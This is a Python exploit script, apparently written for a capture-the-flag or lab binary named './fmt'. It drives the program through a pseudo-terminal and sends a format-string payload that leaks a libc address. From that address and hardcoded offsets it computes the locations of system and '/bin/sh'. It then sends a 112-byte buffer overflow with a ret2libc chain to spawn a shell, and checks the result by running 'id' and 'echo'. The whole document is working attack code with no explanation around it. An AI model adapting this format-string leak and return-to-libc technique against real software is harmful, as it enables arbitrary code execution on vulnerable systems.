#!/usr/bin/env python3
import os, pty, subprocess, struct, time, select, re, tty
FMT=b"%2$p|%6$p\n"
SYSTEM_OFF=0x53d20; EXIT_OFF=0x402f0; STDIN_OFF=0x2365a0; BINSH_OFF=0x1cb167
p32=lambda x:struct.pack("<I",x)
def rd(fd,t=1.0):
    b=b"";end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([fd],[],[],0.1)
        if r:
            try:d=os.read(fd,4096)
            except OSError:break
            if not d:break
            b+=d
    return b
master,slave=pty.openpty(); tty.setraw(slave)
p=subprocess.Popen(["./fmt"],stdin=slave,stdout=slave,stderr=slave,preexec_fn=os.setsid)
os.close(slave)
print(rd(master,0.5))
os.write(master,FMT); b=rd(master,0.5); print(b, "alive",p.poll())
m=re.search(rb"0x[0-9a-f]+\|0x[0-9a-f]+",b); a,b2=m.group(0).split(b"|")
libc=int(a,16)-STDIN_OFF; system=libc+SYSTEM_OFF; binsh=libc+BINSH_OFF
print("libc=%x system=%x binsh=%x"%(libc,system,binsh))
payload=b"A"*112+p32(system)+p32(exit_:=libc+EXIT_OFF)+p32(binsh)
os.write(master,payload+b"\n")
time.sleep(0.3)
print("alive after payload",p.poll())
os.write(master,b"id\n")
time.sleep(0.5)
print("alive after id",p.poll())
print("OUT1",repr(rd(master,1.5)))
os.write(master,b"echo HELLO123\n")
time.sleep(0.5)
print("OUT2",repr(rd(master,1.5)))
print("alive",p.poll())
try:p.kill()
except:pass
